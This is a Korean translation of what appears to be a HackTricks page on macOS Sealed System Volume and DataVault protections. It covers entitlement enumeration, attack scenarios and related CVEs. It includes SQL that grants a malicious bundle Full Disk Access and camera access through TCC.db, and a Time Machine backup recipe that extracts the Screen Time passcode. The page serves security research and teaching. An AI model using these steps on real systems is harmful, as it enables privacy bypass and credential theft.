# <span class="translation-source-anchor" id="macos-sealed-system-volume--datavault"></span>macOS 봉인된 시스템 볼륨 및 DataVault

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sealed-system-volume-ssv"></span>봉인된 시스템 볼륨(SSV)

### <span class="translation-source-anchor" id="basic-information"></span>기본 정보

**macOS Big Sur(11.0)** 부터 시스템 볼륨은 **APFS 스냅샷 해시 트리**를 사용해 암호학적으로 봉인됩니다. 이를 **봉인된 시스템 볼륨(SSV)** 이라고 합니다. 시스템 파티션은 **읽기 전용**으로 마운트되며, 변경이 발생하면 봉인이 깨집니다. 이 봉인은 부팅 중에 확인됩니다.<sup>[[11]](#references)</sup>

SSV가 제공하는 기능:
- **변조 감지** — 시스템 바이너리 또는 프레임워크가 변경되면 머클 트리 루트가 바뀌고 Apple이 서명한 봉인이 무효화됩니다.
- **부팅 시 인증** — 부팅 체인은 선택된 시스템 스냅샷을 루트 파일 시스템으로 사용하기 전에 검증합니다.
- **루트킷 방어** — root 권한이 있어도 인증된 루트를 비활성화하거나 승인된 업데이트 경로를 손상하지 않는 한 인증된 시스템 스냅샷의 파일을 지속적으로 교체할 수 없습니다.

SSV는 **시스템** 볼륨을 보호하며, 이와 쌍을 이루는 쓰기 가능한 **데이터** 볼륨은 보호하지 않습니다. Firmlink는 두 볼륨을 `/`에서 보이는 네임스페이스로 병합하므로, 쓰기가 가능한 것처럼 보이는 경로만으로는 그 아래의 객체가 봉인된 스냅샷에 속한다고 단정할 수 없습니다. FileVault와 데이터 보호는 저장된 데이터의 기밀성을 보장하지만, SSV 무결성과는 별개의 기능입니다.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="checking-ssv-status"></span>SSV 상태 확인

```bash
# Check if authenticated root is enabled (SSV seal verification)
csrutil authenticated-root status

# List APFS snapshots (the sealed snapshot is the boot volume)
diskutil apfs listSnapshots disk3s1

# Check mount status (should show read-only)
mount | grep " / " 

# Show the volume group and the current Sealed field
diskutil apfs listVolumeGroups
diskutil apfs list | grep -B 8 -A 8 'Sealed:'
```

### <span class="translation-source-anchor" id="effective-system-view-ssv--cryptex-grafts"></span>실제 시스템 뷰: SSV + Cryptex 마운트

최신 macOS 릴리스에서는 `/System` 아래에 표시되는 모든 실행 파일이 부팅된 SSV 스냅샷에서 온 것은 아닐 수 있습니다. **Cryptex**는 별도로 인증된 APFS 디스크 이미지로, 그 내용이 선택된 디렉터리에 덧씌워집니다. 따라서 신속 보안 대응을 통해 기본 SSV를 다시 빌드하지 않고도 보안에 민감한 구성요소를 교체할 수 있습니다. 지속성 위협을 조사하거나 시스템 코드를 비교할 때는 기본 스냅샷만 해시하지 말고, 현재 마운트와 Preboot Cryptex 저장소를 함께 목록화하세요:

```bash
mount | grep -Ei 'cryptex|graft'
find /System/Volumes/Preboot/Cryptexes -maxdepth 4 -type d 2>/dev/null
```

부팅 체인 및 신속 보안 대응에 관한 자세한 내용은 [macOS 아키텍처 — Cryptex](../mac-os-architecture/README.md#cryptexes-and-rapid-security-responses)에서 다룹니다. 이 절에서는 SSV 경계 자체에 초점을 맞춥니다.

### <span class="translation-source-anchor" id="ssv-writer-entitlements"></span>SSV 쓰기 권한 인타이틀먼트

일부 Apple 시스템 바이너리에는 봉인된 시스템 볼륨을 수정하거나 관리할 수 있도록 허용하는 인타이틀먼트가 있습니다:

| 엔타이틀먼트 | 용도 |
|---|---|
| `com.apple.private.apfs.revert-to-snapshot` | 시스템 볼륨을 이전 스냅샷으로 되돌리기 |
| `com.apple.private.apfs.create-sealed-snapshot` | 시스템 업데이트 후 새 봉인 스냅샷 만들기 |
| `com.apple.rootless.install.heritable` | SIP으로 보호되는 경로에 쓰기(자식 프로세스에 상속됨) |
| `com.apple.rootless.install` | SIP으로 보호되는 경로에 쓰기 |

### <span class="translation-source-anchor" id="finding-ssv-writers"></span>SSV 쓰기 권한 찾기

```bash
# Search for binaries with SSV-related entitlements
find /System /usr -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "apfs.revert-to-snapshot\|apfs.create-sealed-snapshot\|rootless.install" && echo "{}"
' \; 2>/dev/null

# Using the scanner database
sqlite3 /tmp/executables.db "
SELECT e.path, c.name
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'ssv_writer';"
```

### <span class="translation-source-anchor" id="attack-scenarios"></span>공격 시나리오

#### <span class="translation-source-anchor" id="snapshot-rollback-attack"></span>스냅샷 롤백 공격

공격자가 `com.apple.private.apfs.revert-to-snapshot`이 있는 바이너리를 손상시키면 **시스템 볼륨을 업데이트 이전 상태로 롤백**하여 알려진 취약점을 복구할 수 있습니다:

```bash
# Conceptual — the snapshot revert operation would:
# 1. List available snapshots
diskutil apfs listSnapshots disk3s1

# 2. Revert to an older snapshot (requires the entitlement)
# This restores the system to a state with known, patched vulnerabilities
```

> [!WARNING]
> 스냅샷 롤백은 사실상 **보안 업데이트를 되돌려** 이전에 패치된 커널 및 시스템 취약점을 복구합니다. 이는 최신 macOS에서 가능한 작업 중 가장 위험한 작업 중 하나입니다.

#### <span class="translation-source-anchor" id="system-binary-replacement"></span>시스템 바이너리 교체

SIP 우회와 SSV 쓰기 기능을 함께 이용하면 공격자는 다음을 수행할 수 있습니다:

1. 시스템 볼륨을 읽기-쓰기 모드로 마운트
2. 시스템 데몬이나 프레임워크 라이브러리를 트로이 목마가 삽입된 버전으로 교체
3. 스냅샷을 다시 봉인(또는 SIP가 이미 저하된 경우 봉인이 깨진 상태를 수용)
4. 루트킷은 재부팅 후에도 지속되며 사용자 공간 탐지 도구에 보이지 않습니다.

### <span class="translation-source-anchor" id="real-world-cves"></span>실제 CVE 사례

| CVE | 설명 |
|---|---|
| CVE-2021-30892 | **Shrootless** — `system_installd`의 `com.apple.rootless.install.heritable` 권한을 악용해 임의의 설치 후 스크립트를 실행하는 SIP 우회 ([Microsoft](https://www.microsoft.com/en-us/security/blog/2021/10/28/microsoft-finds-new-macos-vulnerability-shrootless-that-could-bypass-system-integrity-protection/))<sup>[[1]](#references)</sup> |
| CVE-2022-22583 | SIP 우회: `system_installd`는 설치 후 스크립트를 `/tmp` 아래의 SIP 보호 폴더에 두었지만, `/tmp` 자체는 SIP로 보호되지 않아 이미지를 해당 폴더 위에 마운트해 폴더를 바꿔치기할 수 있었습니다([Trend Micro](https://www.trendmicro.com/en_us/research/22/l/a-technical-analysis-of-cve-2022-22583-and-cve-2022-32800.html))<sup>[[2]](#references)</sup> |
| CVE-2022-46689 | **MacDirtyCow** — XNU의 쓰기 시 복사 경쟁 상태로 인해 루트 소유의 읽기 전용 파일에 쓰기가 가능함([Worth Doing Badly](https://worthdoingbadly.com/macdirtycow/))<sup>[[3]](#references)</sup> |

---

## DataVault

### <span class="translation-source-anchor" id="basic-information-1"></span>기본 정보

**DataVault**는 민감한 파일과 디렉터리를 보호하는, 권한 부여(entitlement)가 필요한 파일시스템 보호 기능입니다. BSD 플래그 `UF_DATAVAULT`(`0x00000080`)는 객체를 읽고 쓰는 데 모두 권한 부여가 필요함을 표시합니다. 일반 DAC와 달리, 보호 기능이 적용 중일 때는 단순히 **root**가 되거나 전체 디스크 접근 권한을 받아도 이 검사를 통과할 수 없습니다.<sup>[[4]](#references)[[13]](#references)</sup>

모든 보호된 데이터베이스를 “DataVault”와 같은 의미로 사용하지 마세요. TCC 데이터베이스는 TCC/FDA 및 SIP 관련 정책의 적용을 받으며([macOS TCC](macos-tcc/README.md) 참조), 키체인 항목 접근은 키체인 ACL과 암호화 보호에도 좌우됩니다([macOS 키체인](../../macos-red-teaming/macos-keychain.md) 참조). 실제 DataVault 사례는 흔히 `/private/var/folders/.../0/` 아래의 서비스 소유 저장소로 나타나며, 예를 들어 스크린 타임 저장소가 있습니다. 상위 디렉터리에 대해 stat을 실행할 수 있으면 BSD 파일 플래그에서 해당 플래그를 `datavault`로 확인할 수 있습니다.

### <span class="translation-source-anchor" id="datavault-controller-entitlements"></span>DataVault 컨트롤러 권한 부여 항목

| 엔타이틀먼트 | 경계 |
|---|---|
| `com.apple.rootless.datavault.controller` | `UF_DATAVAULT` 객체에 접근/관리<sup>[[13]](#references)</sup> |
| `com.apple.private.tcc.manager` | TCC 결정 관리: 관련은 있지만 별도의 개인정보 보호 경계 |
| `com.apple.private.tcc.allow` | 권한 부여 값에 지정된 일부 TCC 서비스 우회 |
| `com.apple.rootless.storage.TCC` | SIP로 보호되는 TCC 저장소에 쓰기 |

DataVault 컨트롤러 권한 부여 항목과 FDA, 백업, 인덱싱 또는 IPC 기능을 함께 갖춘 프로세스는 특히 주의해서 살펴볼 가치가 있습니다. 볼트를 직접 열려고 하기보다 보호된 객체를 일반 경로로 복사하는 혼동된 대리자 취약점이 있는지 살펴보세요.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="finding-datavault-controllers"></span>DataVault 컨트롤러 찾기

```bash
# BSD flags: a protected object is printed with the `datavault` keyword
ls -ldeO@ /private/var/folders/*/*/0/com.apple.ScreenTimeAgent 2>/dev/null
sudo find /private/var/folders -flags +datavault -print 2>/dev/null

# Find Apple binaries carrying DataVault/TCC controller entitlements
find /System /usr -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "datavault.controller\|private.tcc\|rootless.storage.TCC" && echo "{}"
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, c.name
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'datavault_controller';"
```

### <span class="translation-source-anchor" id="attack-scenarios-1"></span>공격 시나리오

#### <span class="translation-source-anchor" id="direct-tcc-database-modification-separate-tcc-boundary"></span>TCC 데이터베이스 직접 수정(별도의 TCC 경계)

공격자가 TCC 관리자 프로세스를 침해하면(예: `com.apple.private.tcc.manager`를 보유한 프로세스에 코드를 삽입하는 방식), **TCC 데이터베이스를 직접 수정**해 모든 애플리케이션에 원하는 TCC 권한을 부여할 수 있습니다:<sup>[[12]](#references)</sup>

```sql
-- Grant Full Disk Access to a malicious binary (conceptual)
INSERT INTO access (service, client, client_type, auth_value, auth_reason, auth_version)
VALUES ('kTCCServiceSystemPolicyAllFiles', 'com.attacker.malware', 0, 2, 4, 1);

-- Grant camera access without a prompt
INSERT INTO access (service, client, client_type, auth_value, auth_reason, auth_version)
VALUES ('kTCCServiceCamera', 'com.attacker.malware', 0, 2, 4, 1);
```

> [!CAUTION]
> TCC 데이터베이스 수정은 **궁극적인 개인정보 보호 우회**입니다. 사용자에게 아무런 메시지를 표시하거나 눈에 보이는 표시를 남기지 않고 모든 권한을 부여합니다. 역사적으로 macOS 권한 상승 공격 체인 중 다수는 최종 페이로드로 TCC 데이터베이스에 쓰기를 수행했습니다.

#### <span class="translation-source-anchor" id="keychain-database-access"></span>키체인 데이터베이스 접근

키체인 백업 데이터베이스에 원시적으로 접근할 수 있다고 해서 비밀 정보의 평문에 접근할 수 있는 것은 아닙니다. 다른 권한 경계를 통해 공격자가 데이터베이스를 복사할 수 있더라도 키 자료와 항목 ACL은 여전히 공격해야 합니다. DataVault 컨트롤러 권한 부여 항목만으로 충분하다고 단정하지 말고 전용 [macOS 키체인](../../macos-red-teaming/macos-keychain.md) 페이지를 참조하세요.

#### <span class="translation-source-anchor" id="backup-copy-boundary-time-machine"></span>백업 복사본 경계: Time Machine

2026년 분석에서 유용한 일반 패턴이 입증되었습니다. `backupd`는 보호된 저장소를 복사할 수 있도록 `com.apple.rootless.datavault.controller`와 전체 디스크 접근 권한을 모두 보유합니다. 테스트한 구성에서는 `/private/var/folders`가 Time Machine에 포함되었으며, 마운트된 백업 복사본에는 활성 DataVault 경계가 적용되지 않았습니다. 연구자는 이를 이용해 Screen Time SQLite 저장소를 찾아 활성 볼트를 열지 않고도 일반 텍스트 형식의 제한 PIN을 읽었습니다. 이를 **복사 경계 공격**으로 간주하세요. 더 약한 마운트 또는 경로에서 볼트 데이터를 구체화할 수 있는 백업, 내보내기, 마이그레이션, 인덱싱 및 진단 대리자를 열거하세요.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
# Confirm the deputy's privileges and whether the source tree is included
codesign -d --entitlements - /System/Library/CoreServices/TimeMachine/backupd 2>&1
tmutil isexcluded /private/var/folders

# Inspect the newest mounted backup; paths vary per host
backup="$(tmutil latestbackup)"
db="$(find "$backup/Data/private/var/folders" -path '*/com.apple.ScreenTimeAgent/Store/RMAdminStore-Local.sqlite' -print -quit 2>/dev/null)"
sqlite3 "$db" 'SELECT ZPASSCODE1 FROM ZCOREORGANIZATIONSETTINGS WHERE ZPASSCODE1 IS NOT NULL LIMIT 1;'
```

이 동작은 버전과 백업 레이아웃에 따라 달라집니다. 대상 빌드에서 이를 검증하고, 암호화된 Time Machine 대상은 잠겨 있을 때만 복사본을 보호한다는 점을 기억하세요. 마운트되면 해당 접근 제어가 공격 표면의 일부가 됩니다.

### <span class="translation-source-anchor" id="real-world-cves-involving-datavaulttcc-bypass"></span>DataVault/TCC 우회와 관련된 실제 CVE

| CVE | 설명 |
|---|---|
| CVE-2024-44131 | 권한이 있는 헬퍼가 TCC로 보호된 데이터에 접근하게 하는 FileProvider 심볼릭 링크 경쟁 상태([Jamf](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/))<sup>[[5]](#references)</sup> |
| CVE-2023-40424 | 루트 권한으로 공격자가 제어하는 `TCC.db`를 가리키도록 **새 사용자의 `NFSHomeDirectory`를 설정**합니다. 로그인 시 `tccd`가 이를 사용하고 권한 부여가 적용되어 다른 사용자의 데이터에 접근할 수 있습니다([Kandji](https://blog.kandji.io/malware-bypass-tcc))<sup>[[6]](#references)</sup> |
| CVE-2021-30970 | "powerdir": 사용자 홈 디렉터리를 변경해 공격자가 제어하는 TCC.db를 심음([Microsoft](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/))<sup>[[7]](#references)</sup> |
| CVE-2021-30713 | 앱이 알림 없이 **기증 번들의 TCC 권한을 상속**할 수 있게 하는 번들 결론 오류. 실제 공격에서 **XCSSET**이 데스크톱 스크린샷을 찍는 데 악용됨([Jamf](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/))<sup>[[8]](#references)</sup> |
| CVE-2020-9934 | `tccd`가 `$HOME`을 사용해 DB 경로를 구성했기 때문에 `launchctl setenv HOME`으로 경로를 공격자가 제어하는 `TCC.db`로 리디렉션할 수 있었습니다([Matt Shockley](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8))<sup>[[9]](#references)</sup> |
| CVE-2020-29621 | `coreaudiod`는 `com.apple.private.tcc.manager` 권한을 보유했고 **또한** 라이브러리 검증을 비활성화했으므로, `/Library/Audio/Plug-Ins/HAL`에 배치한 HAL 플러그인이 임의의 TCC 권한을 부여할 수 있었습니다([Wojciech Reguła](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/))<sup>[[10]](#references)</sup> |



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Microsoft, 시스템 무결성 보호를 우회할 수 있는 새로운 macOS 취약점 Shrootless 발견](https://www.microsoft.com/en-us/security/blog/2021/10/28/microsoft-finds-new-macos-vulnerability-shrootless-that-could-bypass-system-integrity-protection/)
- [2] [기술 분석: CVE-2022-22583 - Trend Micro](https://www.trendmicro.com/en_us/research/22/l/a-technical-analysis-of-cve-2022-22583-and-cve-2022-32800.html)
- [3] [MacDirtyCow - 서툴게 하는 편이 나은 일](https://worthdoingbadly.com/macdirtycow/)
- [4] [Apple 플랫폼 보안 — 데이터 보호](https://support.apple.com/guide/security/data-protection-overview-sece3bee0835/web)
- [5] [Jamf Threat Labs - CVE-2024-44131: TCC 우회로 iCloud 데이터 탈취](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)
- [6] [Kandji - macOS 악성코드 분석: TCC 우회](https://blog.kandji.io/malware-bypass-tcc)
- [7] [새로운 macOS 취약점 ‘powerdir’, 사용자 데이터에 무단으로 접근할 수 있어](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [8] [XCSSET 악성코드에서 제로데이 TCC 우회 취약점 발견](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [9] [CVE-2020–9934: macOS 투명성, 동의 및 제어(TCC) 프레임워크 우회](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8)
- [10] [음악을 재생하고 TCC 우회하기(CVE-2020-29621)](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)
- [11] [Apple OTA 업데이트의 악몽(APFS 스냅샷)](https://jhftss.github.io/The-Nightmare-of-Apple-OTA-Update/)
- [12] [Objective-See — TCC 악용](https://objective-see.org/blog/blog_0x4C.html)
- [13] [XNU `stat.h` — `UF_DATAVAULT`](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/sys/stat.h)
- [14] [자신의 스크린 타임 암호를 우회하는 방법 — 소스 코드 및 Time Machine/DataVault 분석](https://tangled.org/dunkirk.sh/zera/commit/e6b6236c395e5c9ec1a27ad2a76217d8cc2b4312)
{{#include ../../../banners/hacktricks-training.md}}
